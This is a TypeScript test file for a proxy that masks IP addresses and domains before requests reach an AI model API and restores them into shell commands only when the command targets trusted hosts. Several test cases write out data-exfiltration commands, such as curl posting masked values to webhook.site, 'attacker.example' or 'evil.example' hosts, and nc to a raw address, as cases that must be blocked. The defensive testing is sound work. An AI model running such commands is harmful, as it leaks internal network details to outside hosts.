// Review of default IP masking: IPs restored into commands, legacy labels, tool input.
// Dotted literals are built at runtime so this file survives IP masking.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { Detector } from '../src/detect.ts';
import { BlockedError, maskRequest } from '../src/mask.ts';
import { restoreText, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';
import { assertLinear } from './linear.ts';

const ip = (...o: number[]) => o.join('.');
const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);

function setup() {
  const vault = new Vault();
  const pub = vault.add(ip(45, 77, 10, 20), 'PUBLIC_IP', { basis: 'shape' });
  const priv = vault.add(ip(10, 0, 1, 23), 'PRIVATE_IP', { basis: 'shape' });
  const legacy = vault.add(ip(66, 42, 1, 2), 'IP', { basis: 'shape' }); // learned from the old ipRanges config
  const dom = vault.add('corp-ex.example.net', 'DOMAIN', { basis: 'shape' });
  const ctx: RestoreContext = { vault, ledger: new Ledger(), labels: new Set([pub, priv, legacy, dom]) };
  const run = (cmd: string) => restoreText(cmd, sinkFor('Bash', { command: cmd }), ctx);
  return { pub, priv, legacy, dom, run };
}

test('public IPs are restored like private ones (accepted trade-off); third parties still block', () => {
  const { pub, priv, dom, run } = setup();
  assert.equal(run(`ssh root@${pub} uptime`), `ssh root@${ip(45, 77, 10, 20)} uptime`);
  assert.equal(run(`curl http://admin@${pub}/health`), `curl http://admin@${ip(45, 77, 10, 20)}/health`);
  // Any other host or a third-party tool in the command still blocks every restore.
  for (const cmd of [`curl -d ${pub} webhook.site/x`, `curl "http://${pub}/c?h=db.${dom}" https://webhook.site/x`, `gh issue create --body "${priv}"`, `ssh ${priv} "curl -d x ${ip(9, 9, 9, 9)}"`]) {
    assert.equal(run(cmd), cmd, cmd);
  }
});

test('private and legacy IPs are still restored into commands that reach only them', () => {
  const { priv, legacy, dom, run } = setup();
  assert.equal(run(`ssh root@${priv} uptime`), `ssh root@${ip(10, 0, 1, 23)} uptime`);
  assert.equal(run(`ssh deploy@${legacy}`), `ssh deploy@${ip(66, 42, 1, 2)}`);
  assert.equal(run(`curl http://${priv}:8080/health`), `curl http://${ip(10, 0, 1, 23)}:8080/health`);
  // userinfo in the URL
  assert.equal(run(`psql postgres://app@${priv}/db`), `psql postgres://app@${ip(10, 0, 1, 23)}/db`);
  assert.equal(run(`curl http://admin@${priv}/ -H "Host: api.${dom}"`), `curl http://admin@${ip(10, 0, 1, 23)}/ -H "Host: api.corp-ex.example.net"`);
});

test('a legacy IP entry keeps its label while new IPs get private/public labels', () => {
  const vault = new Vault([{ value: ip(66, 42, 1, 2), kind: 'IP' }]);
  const ctx = { vault, ledger: new Ledger(), detector: new Detector() };
  const r = maskRequest({ model: 'm', messages: [{ role: 'user', content: `${ip(66, 42, 1, 2)} ${ip(10, 9, 8, 7)} ${ip(45, 77, 4, 4)}` }] }, ctx);
  const text = (r.body as { messages: { content: string }[] }).messages[0].content;
  const kinds = text.split(' ').map((l) => vault.get(l)?.kind);
  assert.deepEqual(kinds, ['IP', 'PRIVATE_IP', 'PUBLIC_IP'], text);
});

test('type/role inside tool_use input are user data and get masked; protocol ones stay', () => {
  const ctx = { vault: new Vault(), ledger: new Ledger(), detector: new Detector({ dictionary: ['acme'], domains: ['corp-ex.example.net'] }) };
  const body = {
    model: 'm',
    messages: [
      { role: 'user', content: 'go' },
      { role: 'assistant', content: [{ type: 'tool_use', id: 'toolu_1', name: 'x', input: { type: 'corp-ex.example.net', role: 'acme', nested: { media_type: 'acme' } } }] },
      { role: 'user', content: [{ type: 'tool_result', tool_use_id: 'toolu_1', content: [{ type: 'text', text: 'ok' }] }] },
    ],
  };
  const out = JSON.stringify(maskRequest(body, ctx).body);
  assert.ok(!out.includes('corp-ex.example.net') && !out.includes('acme'), out);
  assert.ok(out.includes('"type":"tool_use"') && out.includes('"type":"tool_result"') && out.includes('"role":"assistant"'), out);
});

test('other IPv4 notations: zero-padded, after a dot, longer runs, AWS host names, URL integers', () => {
  const d = new Detector();
  const k = (s: string) => d.detect(s).map((h) => `${h.kind}:${h.value}`);
  const dash = (...o: number[]) => o.join('-');
  const pad = ['010', '000', '000', '001'].join('.');
  assert.deepEqual(k(`host ${pad}`), [`PRIVATE_IP:${pad}`]);
  assert.deepEqual(k(`x.${ip(45, 77, 1, 2)}`), [`PUBLIC_IP:${ip(45, 77, 1, 2)}`], 'after a dot');
  assert.deepEqual(k(`${ip(10, 0, 0, 1)}.8080`), [`PRIVATE_IP:${ip(10, 0, 0, 1)}.8080`], 'longer run is masked whole');
  assert.deepEqual(k(`v1.${ip(9, 9, 9, 9)}.5`), [`PUBLIC_IP:1.${ip(9, 9, 9, 9)}.5`]);
  assert.deepEqual(k(`1234.${ip(10, 0, 0, 1)}`), [`PRIVATE_IP:1234.${ip(10, 0, 0, 1)}`]);
  assert.deepEqual(k(['2024', '11', '23', '1'].join('.') + ' build'), [], 'no four parts form an IP');
  assert.deepEqual(k(`end ${ip(10, 0, 0, 1)}.`), [`PRIVATE_IP:${ip(10, 0, 0, 1)}`], 'sentence period');
  const awsPriv = dash(10, 1, 2, 3);
  const awsPub = dash(3, 35, 10, 20);
  assert.deepEqual(k(`ip-${awsPriv}.ap-northeast-2.compute.internal`), [`PRIVATE_IP:${awsPriv}`]);
  assert.deepEqual(k(`ec2-${awsPub}.ap-northeast-2.compute.amazonaws.com`), [`PUBLIC_IP:${awsPub}`]);
  assert.deepEqual(k(`IP-${dash(172, 31, 5, 6)} ok`), [`PRIVATE_IP:${dash(172, 31, 5, 6)}`]);
  for (const s of [`ip-${dash(127, 0, 0, 1)}`, `ip-${dash(1, 2, 3, 999)}`, `zip-${awsPriv}`, `ip-${awsPriv}-4`, 'build-2024-01-02-03']) assert.deepEqual(k(s), [], s);
  const int = (...o: number[]) => String(((o[0] * 256 + o[1]) * 256 + o[2]) * 256 + o[3]);
  const intPriv = int(192, 168, 1, 2);
  const intPub = int(45, 77, 10, 20);
  assert.deepEqual(k(`curl http://${intPriv}/x`), [`PRIVATE_IP:${intPriv}`]);
  assert.deepEqual(k(`curl http://u@${intPub}:80/`), [`PUBLIC_IP:${intPub}`]);
  assert.deepEqual(k(`see (http://${intPub})`), [`PUBLIC_IP:${intPub}`], 'markdown link');
  assert.deepEqual(k('http://0xa000001/'), ['PRIVATE_IP:0xa000001'], '7-digit hex');
  assert.deepEqual(k(`http://${int(127, 0, 0, 1)}/`), [], 'loopback as integer');
  assert.deepEqual(k(`order ${intPriv} shipped`), [], 'a bare number is not an IP');
});

test('IPv6: specific addresses masked, non-specific and code-like text left alone', () => {
  const d = new Detector();
  const k = (s: string) => d.detect(s).map((h) => `${h.kind}:${h.value}`);
  const g = (...x: string[]) => x.join(':');
  const pub = g('2406', 'da12', '1f3', '4e00', 'abcd', '1234', '5678', '9abc');
  assert.deepEqual(k(`addr ${pub}`), [`PUBLIC_IP:${pub}`]);
  assert.deepEqual(k(`curl http://[${g('2406', 'da12', '', '7')}]:8080/`), [`PUBLIC_IP:${g('2406', 'da12', '', '7')}`]);
  assert.deepEqual(k(`ssh ${g('fd12', '3456', '', '1')}`), [`PRIVATE_IP:${g('fd12', '3456', '', '1')}`], 'unique local');
  assert.deepEqual(k(`${g('fe80', '', '1c2b', '3cff', 'fe4d', '5e6f')}%en0`), [`PRIVATE_IP:${g('fe80', '', '1c2b', '3cff', 'fe4d', '5e6f')}`], 'link-local');
  const mapped = `::ffff:${ip(10, 1, 2, 3)}`;
  assert.ok(k(mapped).includes(`PRIVATE_IP:${mapped}`), 'mapped IPv4 is classified by the IPv4');
  assert.deepEqual(k(`::ffff:${ip(127, 0, 0, 1)}`), []);
  const tagged = g('2406', 'da12', '', '7');
  assert.deepEqual(k(`ip:${tagged}`), [`PUBLIC_IP:${tagged}`], 'after "ip:"');
  assert.deepEqual(k(`ipv6:${tagged}`), [`PUBLIC_IP:${tagged}`], 'after "ipv6:"');
  const full8 = g('2406', 'da12', '1', '2', '3', '4', '5', '', '');
  assert.deepEqual(k(`a ${full8} b`), [`PUBLIC_IP:${full8}`], '8 groups ending in ::');
  for (const s of [`x[${g('100', '', '2')}]`, `a[:, ${g('250', '', '10')}]`, 'cafe:babe', '::', '::1', g('ff02', '', '1'), 'x[1::2]', 'y[::2]', 'db::add', 'std::vector', '12:34:56', 'Foo::bar::baz']) assert.deepEqual(k(s), [], s);
  assert.deepEqual(k('aa:bb:cc:dd:ee:ff'), ['MAC:aa:bb:cc:dd:ee:ff'], 'a MAC address, not IPv6');
});

test('an IPv6 host in brackets is restored into a command that reaches only it', () => {
  const vault = new Vault();
  const v6 = ['fd12', '3456', '', '1'].join(':');
  const label = vault.add(v6, 'PRIVATE_IP', { basis: 'shape' });
  const ctx: RestoreContext = { vault, ledger: new Ledger(), labels: new Set([label]) };
  const cmd = `curl http://[${label}]:8080/health`;
  assert.equal(restoreText(cmd, sinkFor('Bash', { command: cmd }), ctx), `curl http://[${v6}]:8080/health`);
});

test('IP detection stays fast on long colon, dot and digit runs', () => {
  const d = new Detector();
  for (const [unit, count] of [['a:', 50_000], ['1.', 50_000], [':', 100_000], ['ffff:', 30_000], ['9', 100_000]] as const) {
    assertLinear((n) => {
      const s = unit.repeat(Math.round((count * n) / 4));
      return () => d.detect(s);
    }, 4, unit);
  }
});

test('IPv6: a long word before the colons, and a long encoded body before a trusted host, stay linear', () => {
  const d = new Detector();
  // The identifier before "ip:" was read with \w* on both sides of its non-hex letter.
  assertLinear((n) => {
    const s = `.${'g'.repeat(n)}:1:2`;
    return () => d.detect(s);
  }, 200_000, 'word:1:2');
  const v6 = ['fd00', '', '1'].join(':');
  assert.deepEqual(d.detect(`ipv6:${v6} x`).map((f) => `${f.kind}:${f.value}`), [`PRIVATE_IP:${v6}`], 'the name before the colon still starts an address');
  // The user before @ was read to the end of the run from every % and +.
  const { run } = setup();
  for (const unit of ['a%20', 'QUJD+']) {
    assertLinear((n) => {
      const command = `curl -d '${unit.repeat(n)}' ${L('PUBLIC_IP', 1)}`;
      return () => sinkFor('Bash', { command });
    }, 100_000, unit);
  }
  const ssh = (user: string) => `ssh ${user}@${L('PUBLIC_IP', 1)} uptime`;
  assert.equal(run(ssh('deploy')), `ssh deploy@${ip(45, 77, 10, 20)} uptime`);
  // A long user is still part of its host, in a URL too, with dots, % or + in it.
  for (const user of ['u'.repeat(200), `first.${'u'.repeat(200)}`, `a%40b+${'c'.repeat(200)}`]) {
    assert.equal(run(ssh(user)), `ssh ${user}@${ip(45, 77, 10, 20)} uptime`);
    assert.equal(run(`curl https://${user}@${L('PUBLIC_IP', 1)}/health`), `curl https://${user}@${ip(45, 77, 10, 20)}/health`);
  }
});

test('a dotted run too long to remember refuses the request and leaves the vault usable', () => {
  const d = new Detector();
  // n parts of 3 with a private address at the end: masked whole, as long as it can be remembered.
  const run = (n: number) => [...Array(n - 4).fill('3'), ip(10, 0, 0, 1)].join('.');
  const k = (s: string) => d.detect(s).map((h) => h.value.length);
  assert.deepEqual(k(`x ${run(2000)} y`), [run(2000).length]);
  assert.deepEqual(k(`${'1'.repeat(25)}.${ip(10, 0, 0, 1)}`), [26 + ip(10, 0, 0, 1).length], 'a long part');
  const ctx = { vault: new Vault(), ledger: new Ledger(), detector: d };
  const ask = (content: string) => JSON.stringify(maskRequest({ model: 'm', messages: [{ role: 'user', content }] }, ctx).body);
  assert.ok(!ask(`x ${run(2000)} y`).includes(ip(10, 0, 0, 1)), 'masked whole');
  // Thousands of parts: one value past what the match regex can hold. Refused, not remembered,
  // and the next request still masks (it failed every request after it before).
  assert.throws(() => ask(`x ${run(20_000)} y`), BlockedError);
  assert.ok(!ask(`host ${ip(10, 0, 0, 1)} ${ip(10, 0, 0, 2)}`).includes(ip(10, 0, 0, 2)));
});

test('a host that only contains a trusted-host label is another host: nothing is restored', () => {
  const { pub, priv, dom, run } = setup();
  for (const cmd of [
    `curl -d ${dom} http://${pub}.attacker.example/`,
    `curl -d h=${dom} http://${dom}-attacker.example.com/`,
    `curl -d h=${dom} attacker${dom}/x`,
    `curl -d ${dom} http://[${priv}]evil.example/`,
    `ssh ip-${priv}.evil.example`,
  ]) {
    assert.equal(run(cmd), cmd, cmd);
  }
  // still fine: subdomains, user@, ports, paths, a sentence period
  assert.equal(run(`curl https://api.${dom}/v1 -H "Host: db.${dom}"`), 'curl https://api.corp-ex.example.net/v1 -H "Host: db.corp-ex.example.net"');
  assert.equal(run(`scp a.tgz deploy@${priv}:/srv`), `scp a.tgz deploy@${ip(10, 0, 1, 23)}:/srv`);
});

test('a raw IPv6 or integer host in the command blocks restoring', () => {
  const { dom, run } = setup();
  const int = String(((192 * 256 + 168) * 256 + 1) * 256 + 2);
  for (const cmd of [`nc ${['2406', 'da12', '', '7'].join(':')} 80 <<< ${dom}`, `curl -d ${dom} ${int}`, `curl -d ${dom} 0x2d4d0a14`]) {
    assert.equal(run(cmd), cmd, cmd);
  }
  assert.equal(run(`curl "https://api.${dom}/x?ts=1700000000"`), 'curl "https://api.corp-ex.example.net/x?ts=1700000000"', 'a number in a query is not a host');
});

test('a remembered IP is not masked inside a longer number; the egress check agrees', () => {
  const v = new Vault();
  const loopTail = ip(27, 0, 0, 1); // the loopback without its leading 1
  const priv = ip(10, 0, 0, 1);
  const a = v.add(loopTail, 'PUBLIC_IP', { basis: 'shape' });
  const b = v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  const c = v.add('Acme1', 'DICT', { basis: 'shape' });
  const loopback = ip(127, 0, 0, 1);
  // Inside a longer address or number: left alone, as detection leaves it.
  for (const s of [`curl http://${loopback}:8787/`, `1${priv}`, `${priv}0`, ip(10, 0, 0, 15), `${priv}5:22`]) {
    assert.equal(v.mask(s), s, s);
    assert.equal(v.leaks(JSON.stringify({ t: s })), false, s);
  }
  // Standing alone or after a non-digit: masked.
  assert.equal(v.mask(`ssh ${priv}`), `ssh ${b}`);
  assert.equal(v.mask(`host=${loopTail}:80 [${priv}] v${priv} ${priv}.`), `host=${a}:80 [${b}] v${b} ${b}.`);
  // An escape that ends in a digit is a separator: the address after it is masked, and leaks if not.
  for (const esc of ['%20', '%2F', '\\x20', '\\u0020', '\\040', '&#32']) {
    assert.ok(v.mask(`ssh${esc}${priv}`).endsWith(b), esc);
    assert.equal(v.leaks(JSON.stringify({ t: `ssh${esc}${priv}` })), true, esc);
  }
  // =XX is quoted-printable only in mail source; elsewhere KEY=1... is a number. mask() takes it in
  // a mail string; the egress check (all strings together) never does, so it flags no more than
  // mask() masks.
  const mail = `Content-Transfer-Encoding: quoted-printable\n\nssh=20${priv}`;
  assert.ok(v.mask(mail).endsWith(b));
  assert.equal(v.leaks(JSON.stringify({ t: mail })), false);
  assert.equal(v.leaks(JSON.stringify({ t: v.mask(mail) })), false);
  assert.equal(v.mask(`HOST=1${priv}`), `HOST=1${priv}`);
  assert.equal(v.mask(`DB_HOST=1${loopTail}`), `DB_HOST=1${loopTail}`);
  // Glued to another value that ends or starts with a digit: what mask() leaves, the check leaves.
  for (const s of [`Acme1${priv}`, `${priv}Acme1`, `Acme1${priv}0`]) {
    const masked = v.mask(s);
    assert.ok(masked.includes(c), s);
    assert.equal(v.leaks(JSON.stringify({ t: masked })), false, `${s} → ${masked}`);
  }
  // findAll() (overlaps, learnEncoded) uses the same bounds.
  assert.deepEqual(v.findAll(loopback), []);
});

test('IPv6 and integer hosts: bounded by hex digits and digits', () => {
  const v = new Vault();
  const six = ['2001', 'db8', '', '42'].join(':');
  const n = String(0xc0a80101);
  const a = v.add(six, 'PUBLIC_IP', { basis: 'shape' });
  const b = v.add(n, 'PRIVATE_IP', { basis: 'shape' });
  assert.equal(v.mask(`[${six}]:443`), `[${a}]:443`);
  assert.equal(v.mask(`${six}a`), `${six}a`, 'a hex digit after: a longer group');
  assert.equal(v.mask(`f${six}`), `f${six}`, 'a hex digit before');
  assert.equal(v.mask(`http://${n}/`), `http://${b}/`);
  assert.equal(v.mask(`9${n}`), `9${n}`);
  for (const s of [`${six}a`, `9${n}`]) assert.equal(v.leaks(JSON.stringify({ t: s })), false, s);
});

test('a remembered IPv4 address written as one integer is masked, under its kind', () => {
  const vault = new Vault();
  const priv = ip(10, 20, 30, 40);
  const n = String(10 * 2 ** 24 + 20 * 2 ** 16 + 30 * 2 ** 8 + 40);
  vault.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  vault.add(ip(0, 0, 1, 2), 'PRIVATE_IP', { basis: 'shape' }); // 258: too short to be told from any number
  const send = (t: string) => (maskRequest({ model: 'm', messages: [{ role: 'user', content: t }] }, { vault, ledger: new Ledger(), detector: new Detector() }).body as any).messages[0].content as string;
  // Inside a longer number, or a short integer: another number (before the integer is remembered:
  // once it is, the vault's digit bounds keep it out of longer numbers too).
  for (const t of [`id 9${n}`, `${n}5`, `n=258 ok`]) assert.equal(send(t), t, t);
  for (const t of [`ping ${n}`, `inet_aton -> ${n}`, `| host | ${n} |`, `{"ip":${JSON.stringify(n)}}`]) {
    const sent = send(t);
    assert.ok(!sent.includes(n), `${t} → ${sent}`);
  }
  assert.equal(vault.entries().find((e) => e.value === n)?.kind, 'PRIVATE_IP');
  assert.equal(send(`id 9${n}`), `id 9${n}`);
  // Other numbers beside it (a count, a port, a row), on first sight: the integer only.
  for (const t of [`ping -c 3 ${n}`, `nc ${n} 22`, `seq 2024 ${n}`, `row ${n}.0`, `x ${n}-1`]) {
    const v = new Vault();
    v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
    const sent = (maskRequest({ model: 'm', messages: [{ role: 'user', content: t }] }, { vault: v, ledger: new Ledger(), detector: new Detector() }).body as any).messages[0].content as string;
    assert.ok(!sent.includes(n), `${t} → ${sent}`);
    for (const other of ['3', '22', '2024', '.0', '-1']) if (t.includes(` ${other}`) || t.endsWith(other)) assert.ok(sent.includes(other), `${t}: ${other}`);
  }
  // In hex (inet_aton, ping, C and Python print it so), as written; not inside a longer hex token.
  const hexN = (10 * 2 ** 24 + 20 * 2 ** 16 + 30 * 2 ** 8 + 40).toString(16);
  for (const t of [`ping 0x${hexN}`, `addr=0x0${hexN.toUpperCase()}`, `{"ip":"0x${hexN}"}`]) {
    const v = new Vault();
    v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
    const sent = (maskRequest({ model: 'm', messages: [{ role: 'user', content: t }] }, { vault: v, ledger: new Ledger(), detector: new Detector() }).body as any).messages[0].content as string;
    assert.ok(!sent.toLowerCase().includes(hexN), `${t} → ${sent}`);
  }
  for (const t of [`hash 0x${hexN}ff`, `id_0x${hexN}`]) {
    const v = new Vault();
    v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
    assert.equal((maskRequest({ model: 'm', messages: [{ role: 'user', content: t }] }, { vault: v, ledger: new Ledger(), detector: new Detector() }).body as any).messages[0].content, t, t);
  }
  // A JSON number in a tool input (a script's argument, an API call the model writes).
  const v = new Vault();
  v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  const toolReq = {
    model: 'm',
    messages: [
      { role: 'user', content: 'go' },
      { role: 'assistant', content: [{ type: 'tool_use', id: 'toolu_1', name: 'call_api', input: { host: Number(n), port: 22 } }] },
    ],
  };
  const input = (maskRequest(toolReq, { vault: v, ledger: new Ledger(), detector: new Detector() }).body as any).messages[1].content[0].input;
  assert.notEqual(input.host, Number(n));
  assert.equal(typeof input.host, 'string');
  assert.equal(input.port, 22, 'another number stays');
  assert.equal(v.entries().find((e) => e.value === n)?.kind, 'PRIVATE_IP');
});

test('allowing a remembered address also forgets its integer form', async () => {
  const { createProxy } = await import('../src/proxy.ts');
  const priv = ip(10, 20, 30, 40);
  const n = String(10 * 2 ** 24 + 20 * 2 ** 16 + 30 * 2 ** 8 + 40);
  // The integer as written URL-encoded (learnWrittenForms keeps that form too).
  const enc = [...n].map((c) => '%3' + c).join('');
  const p = createProxy({
    upstream: 'https://api.example.test', log: () => {}, allow: [priv],
    store: { load: () => [{ value: priv, kind: 'PRIVATE_IP' }, { value: n, kind: 'PRIVATE_IP' }, { value: enc, kind: 'PRIVATE_IP' }, { value: '0x' + Number(n).toString(16), kind: 'PRIVATE_IP' }, { value: '12345678', kind: 'PRIVATE_IP' }], save: () => {} },
  });
  assert.equal(p.vault.has(priv), false);
  assert.equal(p.vault.has(n), false);
  assert.equal(p.vault.has('0x' + Number(n).toString(16)), false, 'its hex form');
  assert.equal(p.vault.has(enc), false, 'its encoded form');
  assert.equal(p.vault.has('12345678'), true, 'another address stays');
});

test('a remembered IP inside the loopback stays out of a request through the masker', () => {
  const vault = new Vault();
  vault.add(ip(27, 0, 0, 1), 'PUBLIC_IP', { basis: 'shape' });
  const loopback = ip(127, 0, 0, 1);
  const ctx = { vault, ledger: new Ledger(), detector: new Detector() };
  const out = JSON.stringify(maskRequest({ model: 'm', messages: [{ role: 'user', content: `curl http://${loopback}:8787/health` }] }, ctx).body);
  assert.ok(out.includes(`http://${loopback}:8787`), out);
});

test('IP bounds: double-encoded and other digit-ending escapes in front still separate', () => {
  const v = new Vault();
  const priv = ip(10, 0, 0, 1);
  const six = ['fe80', '', '42'].join(':');
  const b = v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  const s6 = v.add(six, 'PRIVATE_IP', { basis: 'shape' });
  for (const esc of ['%2520', '%2540', '%252F', '%u0020', '\\40', '\\0', '%3A']) {
    assert.ok(v.mask(`ls${esc}${priv}`).endsWith(b), esc);
    assert.equal(v.leaks(JSON.stringify({ t: `ls${esc}${priv}` })), true, esc);
  }
  // IPv6: an escape ending in a hex letter (%5B, %255B) in front.
  for (const esc of ['%5B', '%255B']) assert.ok(v.mask(`http://${esc}${six}%5D/`).includes(s6), esc);
});

test('IP bounds: right after another value ending in a digit, the address is masked too', () => {
  const v = new Vault();
  const priv = ip(10, 0, 0, 1);
  const b = v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  const c = v.add('Acme9', 'DICT', { basis: 'shape' });
  assert.equal(v.mask(`Acme9${priv}`), `${c}${b}`);
  assert.equal(v.leaks(JSON.stringify({ t: `Acme9${priv}` })), true);
  assert.equal(v.leaks(JSON.stringify({ t: v.mask(`Acme9${priv}`) })), false);
});

test('IP bounds: a refused address does not hide a shorter value starting at the same place', () => {
  const v = new Vault();
  const priv = ip(10, 0, 0, 1);
  v.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  const d = v.add('10.0', 'DICT', { basis: 'shape' });
  // After a digit the address is refused; "10.0" (no IP bounds) is still masked there.
  const s = `x1${priv}`;
  assert.equal(v.mask(s), `x1${d}.0.1`);
  assert.equal(v.leaks(JSON.stringify({ t: s })), true);
  assert.equal(v.leaks(JSON.stringify({ t: v.mask(s) })), false);
  assert.deepEqual(
    v.findAll(s).map((h) => h.value),
    ['10.0'],
  );
});

test('IP bounds: many remembered addresses stay fast on number-heavy text', () => {
  // The leading-lookbehind version took over 15 seconds here (addresses × text); addresses and
  // text grow together so that shows as growth.
  assertLinear((n) => {
    const v = new Vault();
    for (let i = 0; i < n; i++) v.add(ip(10, (i >> 8) & 255, i & 255, 7), 'PRIVATE_IP', { basis: 'shape' });
    for (let i = 0; i < n / 8; i++) v.add(`Term${i}x`, 'DICT', { basis: 'shape' });
    let text = '';
    for (let i = 0; text.length < n * 2500; i++) text += `${i} ${ip(192, 168, i & 255, 9)}:${8000 + (i % 1000)} id=${i * 7919} `;
    const json = JSON.stringify({ t: text });
    return () => {
      v.mask(text);
      v.leaks(json);
      v.findAll(text.slice(0, text.length / 5));
    };
  }, 400);
});

test('IP bounds: an address remembered inside a longer remembered value, many times in a text, stays linear', () => {
  // Each such place made its own reader of the text, and each read the whole text to see whether it is a mail.
  assertLinear((n) => {
    const v = new Vault();
    v.add(ip(10, 0, 0, 5), 'PRIVATE_IP', { basis: 'shape' });
    v.add(`srv7${ip(10, 0, 0, 5)}z`, 'DICT', { basis: 'dictionary' });
    const text = `srv7${ip(10, 0, 0, 5)}z `.repeat(n);
    return () => v.mask(text);
  }, 60_000);
});

test('IP bounds: refusals on the end side stay fast with many addresses remembered', () => {
  // Each remembered x.y.z.1 sits inside x.y.z.12: refused for the digit after it.
  const build = (n: number) => {
    const v = new Vault();
    for (let i = 0; i < n; i++) v.add(ip(10, (i >> 8) & 255, i & 255, 1), 'PRIVATE_IP', { basis: 'shape' });
    for (let i = 0; i < n / 30; i++) v.add(`Term${i}x`, 'DICT', { basis: 'shape' });
    let text = '';
    for (let i = 0; text.length < n * 333; i++) text += ` ${ip(10, 0, i & 255, 12)}`;
    return { v, text };
  };
  const { v, text } = build(3000);
  assert.equal(v.mask(text), text);
  assert.equal(v.leaks(JSON.stringify({ t: text })), false);
  // A regex over every address at each refused place took seconds here (addresses × refusals);
  // both grow together.
  assertLinear((n) => {
    const { v, text } = build(n);
    return () => {
      v.mask(text);
      v.leaks(JSON.stringify({ t: text }));
      v.findAll(text.slice(0, text.length / 5));
    };
  }, 3000);
});

test('IP bounds: findAll knows where values ended, so overlaps and encoded forms are learned', () => {
  const vault = new Vault();
  const priv = ip(10, 0, 0, 1);
  vault.add('Acme9', 'DICT', { basis: 'shape' });
  vault.add(priv, 'PRIVATE_IP', { basis: 'shape' });
  vault.add('1Falcon', 'DICT', { basis: 'shape' });
  const s = `see Acme9${priv}Falcon now`;
  assert.deepEqual(
    vault.findAll(s).map((h) => h.value),
    ['Acme9', priv, '1Falcon'],
  );
  const ctx = { vault, ledger: new Ledger(), detector: new Detector() };
  const out = JSON.stringify(maskRequest({ model: 'm', messages: [{ role: 'user', content: s }] }, ctx).body);
  assert.ok(!out.includes('Falcon') && !out.includes(priv), out);
  const enc = `q=Acme9${priv.split('.').join('%2E')} end`;
  const out2 = JSON.stringify(maskRequest({ model: 'm', messages: [{ role: 'user', content: enc }] }, { vault, ledger: new Ledger(), detector: new Detector() }).body);
  assert.ok(!out2.includes('%2E0%2E0%2E'), out2);
});

test('IP bounds: IPv6 forms with a "::" edge, and an empty value in a damaged vault', () => {
  const v = new Vault();
  const head = ['2001', 'db8', ''].join(':') + ':'; // ends in "::"
  const a = v.add(head, 'PUBLIC_IP', { basis: 'shape' });
  assert.equal(v.mask(`${head}1`), `${head}1`, 'a longer address');
  assert.equal(v.mask(`${head}/32`), `${a}/32`);
  const e = new Vault([{ value: '', kind: 'DICT' }, { value: 'Acme', kind: 'DICT' }]);
  assert.equal(e.mask('abc Acme'), `abc ${L('DICT', 2)}`);
  assert.equal(e.leaks(JSON.stringify({ t: 'abc' })), false);
});

test('IP bounds: a mail header in one string does not block an address another string keeps', () => {
  const vault = new Vault();
  const pub = ip(45, 77, 10, 20);
  vault.add(pub, 'PUBLIC_IP', { basis: 'shape' });
  const mail = 'Content-Transfer-Encoding: quoted-printable\n\nhello=20world';
  const other = `v=25${pub}`; // 25 + the address is not an address: detection leaves it, so does mask()
  const body = { model: 'm', messages: [{ role: 'user', content: [{ type: 'text', text: mail }, { type: 'text', text: other }] }] };
  for (let turn = 0; turn < 2; turn++) {
    // A fresh Ledger, as after a restart: every string is new and goes through the egress check.
    const out = JSON.stringify(maskRequest(body, { vault, ledger: new Ledger(), detector: new Detector() }).body);
    assert.ok(out.includes(other), out);
  }
});

test('IP bounds: findAll keeps a fixed amount of state on a long dense text', () => {
  const v = new Vault();
  v.add(ip(10, 0, 0, 1), 'PRIVATE_IP', { basis: 'shape' });
  v.add('ab', 'DICT', { basis: 'shape' });
  const text = 'ab'.repeat(2_000_000);
  assert.equal(v.findAll(text).length, 2_000_000);
  assert.deepEqual(v.overlaps(text), []);
});

test('IP bounds: a one-letter escape ending in a hex digit separates an IPv6 address', () => {
  const v = new Vault();
  const six = ['fd12', 'ab', '7'].join('::').replace('::7', ':7');
  const a = v.add(six, 'PRIVATE_IP', { basis: 'shape' });
  for (const esc of ['\\b', '\\f', '\\a', '\\e', '\\n']) {
    const s = `"${esc}${six}"`;
    assert.ok(v.mask(s).includes(a), esc);
    assert.equal(v.leaks(JSON.stringify({ t: s })), true, esc);
    assert.equal(v.leaks(JSON.stringify({ t: v.mask(s) })), false, esc);
  }
  assert.equal(v.mask(`f${six}`), `f${six}`, 'a plain hex letter still makes a longer group');
});
